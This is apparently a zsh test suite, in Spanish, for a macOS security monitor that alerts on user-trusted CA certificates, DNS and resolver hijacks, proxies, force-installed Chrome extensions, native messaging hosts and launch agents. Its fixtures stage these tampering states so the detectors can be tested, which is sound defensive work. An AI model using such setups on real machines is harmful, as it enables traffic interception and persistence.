# certs_of_1_1_0 HUELLA…: la 1.1.0 avisó de ellos, y así lo dejó guardado.
certs_of_1_1_0() {
  reset
  finding aviso 13 custom_trust_cert $'CERT usuario\tProxy CA\t'"$*" \
    'Esta Mac confía en un certificado que alguien agregó' "«Proxy CA», agregado como usuario. Huella SHA-256: $*. \
Con un certificado así se pueden leer y falsificar sitios seguros." 'Lo que decía antes.'
  print -rn -- "${(j::)FINDINGS}" | "$PYTHON" -I -B "$LIB/events.py" "$DATA" reconcile --sections 13
}
test_certificates_reviewed_in_1_1_0_do_not_come_back() {
  setup
  export TZ=UTC0
  keychain 'Proxy CA' 250110000500Z 260303100000Z
  local -a hashes=($reply)
  certs_of_1_1_0 $hashes
  pending custom_trust_cert
  review_all
  local before=$(<"$DATA/events.jsonl")
  save 13 check_network_config
  not pending custom_trust_cert
  [[ $(<"$DATA/events.jsonl") == "$before" ]]
  grep -q 'Se creó el 3 de marzo de 2026' "$DATA/open.json"  # sigue ahí, y dice lo nuevo
  script openssl 'exit 1'  # un día no se puede leer la fecha
  save 13 check_network_config
  not pending custom_trust_cert
  rm "$T/bin/openssl"

  mv "$T/certs" "$T/x"  # se quita y se pone otra vez
  save 13 check_network_config
  mv "$T/x" "$T/certs"
  save 13 check_network_config
  not pending custom_trust_cert

  keychain 'Proxy CA' 250110000500Z 260303100000Z 260601000000Z  # uno más, con ese nombre
  save 13 check_network_config
  pending custom_trust_cert
}

# --- Una alerta revisada que cambia ---

# verdict_of SECCIONES REVISIÓN: lo que diría la instalación después de una revisión completa.
verdict_of() {
  reset
  $2
  print -rn -- "${(j::)FINDINGS}" | "$PYTHON" -I -B "$LIB/events.py" "$DATA" reconcile --sections $1 --full
  "$PYTHON" -I -B "$LIB/events.py" "$DATA" verdict 0
}

# comes_back SECCIONES REVISIÓN CÓDIGO ORDEN…: la persona revisa esa alerta, y vuelve a avisar después de la orden.
comes_back() {
  [[ $(verdict_of $1 $2) == alert ]]
  pending $3
  review_all
  [[ $(verdict_of $1 $2) == clean ]]
  "${@[4,-1]}"
  [[ $(verdict_of $1 $2) == alert ]] || { print -r -- "No volvió a avisar: ${@[3,-1]}"; return 1; }
  pending $3
}

# stays_reviewed SECCIONES REVISIÓN ORDEN…: es lo mismo en otro orden, y no vuelve a avisar.
stays_reviewed() {
  review_all
  "${@[3,-1]}"
  [[ $(verdict_of $1 $2) == clean ]] || { print -r -- "Volvió a avisar: ${@[3,-1]}"; return 1; }
}

# dns DIRECCIÓN…: los servidores de Wi-Fi, uno por línea, como los dice networksetup.
dns() { script networksetup "[ \"\$1\" = -getdnsservers ] || { echo primera; echo Wi-Fi; exit; }; printf '%s\n' $*"; }
resolver() {
  mkdir -p "$SYS/etc/resolver"
  print -r -- "nameserver $2" > "$SYS/etc/resolver/$1"
}

test_reviewed_network_change_comes_back_if_it_changes() {
  setup
  system_baseline > "$T/before"
  baseline ${(f)"$(<"$T/before")"}
  proxy 10.0.0.9
  comes_back 13 check_network_config network_changed sed -i '' s/8080/9090/ "$T/bin/scutil"
  proxy ''
  dns 2001:db8::1:53 1.1.1.1
  comes_back 13 check_network_config network_changed dns 2001:db8::2:53 1.1.1.1
  stays_reviewed 13 check_network_config dns 1.1.1.1 2001:db8::2:53
  dns "There aren\\'t any DNS Servers set on Wi-Fi."
  resolver github.com 10.0.0.9
  [[ $(verdict_of 13 check_network_config) == alert ]]
  # Una VPN lo escribe otra vez en cada conexión. Solo cuenta el nombre, como en la línea base.
  stays_reviewed 13 check_network_config resolver github.com 6.6.6.6
  resolver npmjs.org 6.6.6.6
  [[ $(verdict_of 13 check_network_config) == alert ]]
}

# extension_with DATOS: Chrome tiene una sola extensión, con eso en su archivo.
extension_with() {
  mkdir -p "$SUPPORT/Google/Chrome/Default"
  print -r -- '{"extensions": {"settings": {"'${(l:32::a:)}'": '$1'}}}' > "$SUPPORT/Google/Chrome/Default/Preferences"
}

test_reviewed_extension_comes_back_if_it_changes() {
  setup
  local manifest='"manifest": {"name": "x", "update_url": "https://x.example/' location
  local long=${(l:220::l:)}
  extension_with '{"location": 4, "path": "/tmp/uno"}'
  comes_back 6,7,12 check_browsers unpacked_extension extension_with '{"location": 4, "path": "/tmp/otro"}'
  extension_with '{"location": 4, "path": "/x/'$long'/uno"}'
  comes_back 6,7,12 check_browsers unpacked_extension extension_with '{"location": 4, "path": "/x/'$long'/otro"}'
  extension_with '{"location": 8, "path": "/x/uno"}'
  comes_back 6,7,12 check_browsers unpacked_extension extension_with '{"location": 8, "path": "/x/otro"}'
  extension_with '{"location": 7, '$manifest'uno"}}'
  comes_back 6,7,12 check_browsers forced_extension extension_with '{"location": 7, '$manifest'otro"}}'
  extension_with '{"location": 3, "path": "a/1.0", '$manifest'uno"}}'
  comes_back 6,7,12 check_browsers foreign_extension extension_with '{"location": 3, "path": "a/1.0", '$manifest'otro"}}'
  # La carpeta de una que no está suelta cambia con cada versión.
  stays_reviewed 6,7,12 check_browsers extension_with '{"location": 3, "path": "a/2.0", '$manifest'otro"}}'
}

# policy NOMBRE XML: una política de Chrome.
policy() {
  mkdir -p "$SYS/Library/Managed Preferences"
  print -r -- "<plist version=\"1.0\"><dict><key>$1</key>$2</dict></plist>" \
    > "$SYS/Library/Managed Preferences/com.google.Chrome.plist"
}
# list TEXTO…: una lista para policy. settings EXTENSIÓN DIRECCIÓN…: varias extensiones que se instalan solas.
list() { REPLY="<array><string>${(j:</string><string>:)@}</string></array>"; }
settings() {
  local id url
  REPLY='<dict>'
  for id url; do
    REPLY+="<key>$id</key><dict><key>installation_mode</key><string>force_installed</string>"
    REPLY+="<key>update_url</key><string>$url</string></dict>"
  done
  REPLY+='</dict>'
}
list_policy() { list "${@[2,-1]}"; policy $1 "$REPLY"; }
settings_policy() { settings "$@"; policy ExtensionSettings "$REPLY"; }

test_reviewed_policy_comes_back_if_it_changes() {
  setup
  local one=${(l:32::a:)} two=${(l:32::b:)} name code
  local -a many=("https://"{a..j}".example/${(l:40::x:)}")
  mkdir -p "$SUPPORT/Google/Chrome/Default"
  for name code in ExtensionInstallForcelist forced_policy ExtensionInstallSources install_sources_policy; do
    list_policy $name "$one;https://x.example:8080/"
    comes_back 6,7,12 check_browsers $code list_policy $name "$one;https://x.example:9090/"
    list_policy $name $many https://z.example/uno
    comes_back 6,7,12 check_browsers $code list_policy $name $many https://z.example/otro
    stays_reviewed 6,7,12 check_browsers list_policy $name https://z.example/otro $many
  done
  settings_policy $one https://x.example/uno $two https://x.example/uno
  comes_back 6,7,12 check_browsers forced_policy settings_policy $one https://x.example/otro $two https://x.example/uno
  stays_reviewed 6,7,12 check_browsers settings_policy $two https://x.example/uno $one https://x.example/otro
}

# external NOMBRE_DEL_DATO VALOR…: el archivo con el que un programa le ordena a Chrome instalar una extensión.
external() {
  mkdir -p "$SUPPORT/Google/Chrome/External Extensions"
  print -r -- "{\"$1\": \"$2\", \"$3\": \"$4\"}" > "$SUPPORT/Google/Chrome/External Extensions/${(l:32::a:)}.json"
}

test_reviewed_external_extension_comes_back_if_it_changes() {
  setup
  external external_crx /tmp/uno.crx external_version 1
  comes_back 6,7,12 check_browsers external_extension external external_crx /tmp/otro.crx external_version 1
  # Con cada actualización del programa cambia la versión.
  stays_reviewed 6,7,12 check_browsers external external_version 2 external_crx /tmp/otro.crx
  external external_update_url https://x.example/uno x x
  comes_back 6,7,12 check_browsers external_extension external external_update_url https://x.example/otro x x
}

# --- Línea base ---

test_baseline_accepts_what_is_there() {
  setup
  watch_browsers
  launch_item ~/Library/LaunchAgents/$'a\nb.plist' /bin/ls
  launch_item ~/Library/LaunchAgents/"l'été [b]*.plist" /bin/ls
  proxy 10.0.0.9
  trusted_cert 'mkcert ana@mac'
  native_host "$SUPPORT/Google/Chrome" com.example.app /Applications/X.app/host
  extension 1
  mkdir -p "$SUPPORT/Vivaldi/Default"
  head -c 3000 /dev/zero > "$SUPPORT/Vivaldi/Default/Preferences"  # lo que quedó de un navegador desinstalado
  system_baseline > "$T/before"
  rm -r "$SUPPORT/Vivaldi"
  (( ! $#FINDINGS && ! $#BLOCKED ))
  baseline ${(f)"$(<"$T/before")"}
  check_persistence
  check_native_hosts
  check_browsers
  check_network_config
  nothing
  cp -R "$SUPPORT/Google/Chrome/Default" "$SUPPORT/Google/Chrome/Profile 1"
  check_browsers
  found aviso 12 new_profile 'Chrome «Profile 1»'
  found aviso 12 new_extension 'Chrome «Profile 1»'
  (( $#FINDINGS == 2 ))
  reset
  launch_item ~/Library/LaunchAgents/"l'été bcd.plist" /bin/ls  # un nombre no aprueba a otro
  check_persistence
  only aviso 3 new_launch_item "~/Library/LaunchAgents/l'été bcd.plist"
}

# Sin ella no se sabe si lo que cambió ya volvió a como estaba.
test_baseline_that_cannot_be_read_is_blocked() {
  setup
  baseline $'NET proxy\tninguno'
  proxy 10.0.0.9
  remote_access 'Sesión remota'
  stays_open 13 check_network_config network_changed 000 "$DATA/baseline.txt"
  stays_open 13 check_network_config remote_access_enabled 000 "$DATA/baseline.txt"
  launch_item ~/Library/LaunchAgents/a.plist /bin/ls
  stays_open 3 check_persistence new_launch_item 000 "$DATA/baseline.txt"
  chmod 000 "$DATA/baseline.txt"
  check_persistence
  only aviso 3 blocked 'la línea base'
  chmod 600 "$DATA/baseline.txt"
  print -r -- "NET proxy	${(l:1100000::x:)}" > "$DATA/baseline.txt"
  check_persistence
  only aviso 3 blocked 'No se pudo revisar la línea base: es demasiado grande' \
    $'\0'"Mira por qué está así. Si no lo reconoces, $SOURCE"$'\0'
}

test_incomplete_baseline_fails() {
  setup
  system_baseline > /dev/null
  script security 'exit 1'
  not system_baseline > /dev/null
  (( ! $#FINDINGS && ! $#BLOCKED ))
  setup
  watch_browsers
  extension 1
  system_baseline > /dev/null
  chmod 000 "$SUPPORT/Google/Chrome/Default/Preferences"
  not system_baseline > /dev/null
  setup
  watch_browsers
  mkdir -p "$SUPPORT/Vivaldi/NativeMessagingHosts"
  system_baseline > /dev/null
  chmod 000 "$SUPPORT/Vivaldi/NativeMessagingHosts"
  not system_baseline > /dev/null
  chmod 700 "$SUPPORT/Vivaldi/NativeMessagingHosts"
}

# --- Vigilar tu navegador ---

# Apagada no se revisa ningún navegador; encendida sin permiso tampoco, y no es un error de la revisión.
test_browsers_are_checked_only_with_browser_watch_and_permission() {
  setup
  extension 4
  native_host "$SUPPORT/Google/Chrome" com.example.app "$HOME/.local/bin/AbCd1234/host"
  mkdir -p "$HOME/Library/Application Support/com.apple.TCC"
  print x > "$HOME/Library/Application Support/com.apple.TCC/TCC.db"
  full_checks --no-save
  (( ! $#FINDINGS && ! $#BLOCKED ))
  mkdir -p "$DATA"
  print on > "$DATA/browser-watch"
  rm "$HOME/Library/Application Support/com.apple.TCC/TCC.db"
  browser_watch_on
  full_checks --no-save
  (( ! $#FINDINGS && ! $#BLOCKED ))
  print x > "$HOME/Library/Application Support/com.apple.TCC/TCC.db"
  reset
  full_checks --no-save
  found alerta 5 malware_native_host
  found alerta 6 unpacked_extension
  (( $#FINDINGS == 2 && ! $#BLOCKED ))
}

test_browser_checks_are_not_called_when_off_or_without_permission() {
  setup
  local called="$T/navegador"
  check_native_hosts() { print native >> "$called"; }
  check_browsers() { print browsers >> "$called"; }
  check_browser_flags() { print flags >> "$called"; }
  full_checks --no-save
  [[ ! -e $called ]]
  mkdir -p "$DATA"
  print on > "$DATA/browser-watch"
  browser_watch_on
  full_checks --no-save
  [[ ! -e $called ]]
  mkdir -p "$HOME/Library/Application Support/com.apple.TCC"
  print x > "$HOME/Library/Application Support/com.apple.TCC/TCC.db"
  full_checks --no-save
  [[ $(<"$called") == $'flags\nnative\nbrowsers' ]]
}

# Apagada o sin permiso, la parte de navegadores no se guarda en la línea base ni hace fallar el resto.
test_baseline_skips_browsers_when_off_or_without_permission() {
  setup
  proxy 10.0.0.1
  extension 1
  native_host "$SUPPORT/Google/Chrome" com.example.app /Applications/X.app/host
  chmod 000 "$SUPPORT/Google/Chrome"
  system_baseline > "$T/before"
  [[ $(<"$T/before") == *$'NET proxy\tHTTP'* ]]
  [[ $(<"$T/before") != *('NMH '|'MARK browsers')* ]]
  mkdir -p "$DATA"
  print on > "$DATA/browser-watch"
  browser_watch_on
  system_baseline > "$T/without"
  [[ $(<"$T/without") == *$'NET proxy\tHTTP'* ]]
  [[ $(<"$T/without") != *('NMH '|'MARK browsers')* ]]
  chmod 700 "$SUPPORT/Google/Chrome"
  mkdir -p "$HOME/Library/Application Support/com.apple.TCC"
  print x > "$HOME/Library/Application Support/com.apple.TCC/TCC.db"
  system_baseline > "$T/with"
  [[ $(<"$T/with") == *'NMH '* && $(<"$T/with") == *'MARK browsers'* ]]
}

# La línea base guardada con la vigilancia apagada no tiene la marca de los navegadores: lo que ya está no es nuevo.
test_native_host_is_not_new_without_browser_baseline() {
  setup
  native_host "$SUPPORT/Google/Chrome" com.example.app /Applications/X.app/host
  baseline 'LA ~/Library/LaunchAgents/a.plist'
  check_native_hosts
  nothing
  baseline 'MARK browsers' 'LA ~/Library/LaunchAgents/a.plist'
  check_native_hosts
  only aviso 5 new_native_host com.example.app.json
}
